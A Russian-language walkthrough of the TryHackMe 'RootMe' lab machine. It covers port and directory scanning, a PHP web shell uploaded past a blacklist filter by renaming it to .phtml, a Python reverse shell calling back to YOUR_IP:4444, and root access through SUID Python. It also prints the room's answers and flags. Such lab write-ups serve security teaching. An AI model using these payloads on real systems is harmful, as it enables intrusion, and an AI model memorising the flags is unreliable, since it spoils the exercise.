# 💻 RootMe - TryHackMe Writeup
## 📋 Информация о машине
- **Название:** RootMe
- **Платформа:** TryHackMe
- **Уровень сложности:** Easy
- **Дата прохождения:** 25 декабря 2026
- **Цель:** Получить доступ к системе через уязвимую форму загрузки файлов и повысить привилегии до root
## 🔍 Разведка (Reconnaissance)

### 1. Подключение и сканирование портов

Подключаемся к VPN TryHackMe и запускаем Nmap для определения открытых сервисов:

```
nmap -sC -sV -Pn <IP>
```

Результаты показывают два открытых порта:

- 22/tcp — OpenSSH 8.2p1 Ubuntu
- 80/tcp — Apache httpd 2.4.41 (Ubuntu)

![Nmap Scan](img/5.png)

![Nmap Scan](img/6.png)

**📋 Ответы на вопросы комнаты:**
- **How many ports are open?** 2
- **What version of Apache is running?** 2.4.41
- **What service is running on port 22?** ssh
### 2. Поиск скрытых директорий

Используем Gobuster для поиска скрытых путей на веб-сервере:

```
gobuster dir -u http://<IP>/ -w /usr/share/wordlists/dirb/common.txt -t 64 -x php,html,js,txt
```

Сканирование обнаруживает директорию `/panel/`, которая ведет к форме загрузки файлов. Также найдены стандартные пути `/css/`, `/js/` и `/uploads/`.

![Nmap Scan](img/8.png)

**Ответ на вопрос комнаты:**
- **What is the hidden directory?** `/panel/`
## 🚪 Первоначальный доступ (Initial Access)

### 3. Анализ формы загрузки файлов

Переходим в `/panel/`. Видим форму "Select a file to upload". При попытке загрузить PHP-шелл (`shell.php`) получаем ошибку: "PHP nao e permitido!" (PHP не разрешен). Это указывает на наличие blacklist-фильтра по расширению файла.
![Nmap Scan](img/9.png)

![Nmap Scan](img/10.png)

### 4. Обход фильтра загрузки через Burp Suite

Создаем простой PHP-шелл:

```
<?php system($_GET['cmd']); ?>
```

Для обхода блокировки используем Burp Suite. Перехватываем POST-запрос на загрузку и меняем расширение файла в теле запроса с `.php` на `.phtml` (или другое разрешенное расширение, которое сервер интерпретирует как PHP). Также можно изменить Content-Type на `image/jpeg`, чтобы обойти проверку MIME-типа.

![Nmap Scan](img/12.png)

![Nmap Scan](img/13.png)

Файл успешно загружается в директорию `/uploads/`. Проверяем выполнение команд: `http://<IP>/uploads/shell.phtml?cmd=id` Ответ: `uid=33(www-data) gid=33(www-data)`
### 5. Получение Reverse Shell

Запускаем listener на своей машине:

```
nc -lvnp 4444
```

Через веб-шелл отправляем Python payload для обратного соединения:

```
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("YOUR_IP",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
```

Получаем оболочку от имени `www-data`. Находим первый флаг в директории веб-сервера:

```
cat /var/www/html/user.txt
```

![Nmap Scan](img/14.png)

![Nmap Scan](img/15.png)

![Nmap Scan](img/17.png)

**Ответ на вопрос комнаты:**
- **user.txt:** `THM{yOu_gOt_a_sh3ll}`
## ⬆️ Повышение привилегий (Privilege Escalation)

### 6. Поиск векторов повышения привилегий

Ищем файлы с битом SUID:

```
find / -perm -4000 -type f 2>/dev/null
```

В списке находим нестандартный бинарник: `/usr/bin/python`. Наличие интерпретатора Python с SUID-битом позволяет выполнить код от имени root.

![Nmap Scan](img/18.png)

**Ответ на вопрос комнаты:**
- **Which file is weird?** `/usr/bin/python`
### 7. Эксплуатация SUID Python

Используем Python для запуска оболочки root (Скрипт взят с GTFOBINS). Флаг `-p` сохраняет эффективный UID (root), который иначе был бы сброшен:

```
python -c 'import os; os.execl("/bin/sh", "sh", "-p")'
```

Проверяем текущие права (`whoami` возвращает `root`) и читаем финальный флаг:

```
cat /root/root.txt
```

![Nmap Scan](img/19.png)

![Nmap Scan](img/20.png)

**Ответ на вопрос комнаты:**
- **root.txt:** `THM{pr1v1l3g3_3sc4l4t10n}`
## 🏁 Заключение

Машина RootMe демонстрирует классическую цепочку атак на веб-приложение с небезопасной конфигурацией системы.

Цепочка атаки:

1. Обнаружение скрытой панели загрузки файлов через Gobuster
2. Обход blacklist-фильтра расширений через изменение расширения на .phtml в Burp Suite
3. Загрузка веб-шелла и получение начального доступа (www-data)
4. Обнаружение SUID-бинарника Python
5. Использование Python для получения root-оболочки

Ключевые ошибки конфигурации:

- Отсутствие whitelist-проверки загружаемых файлов (blacklist легко обойти)
- Наличие интерпретатора Python с установленным SUID-битом

### 📚 Ключевые навыки:

- **Web Reconnaissance**: Поиск скрытых директорий и анализ форм загрузки.
- **File Upload Bypass**: Обход ограничений на расширения файлов через Burp Suite.
- **Reverse Shell**: Получение стабильного обратного соединения через Python payload.
- **SUID Exploitation**: Использование бинарников с SUID-битом для повышения привилегий.
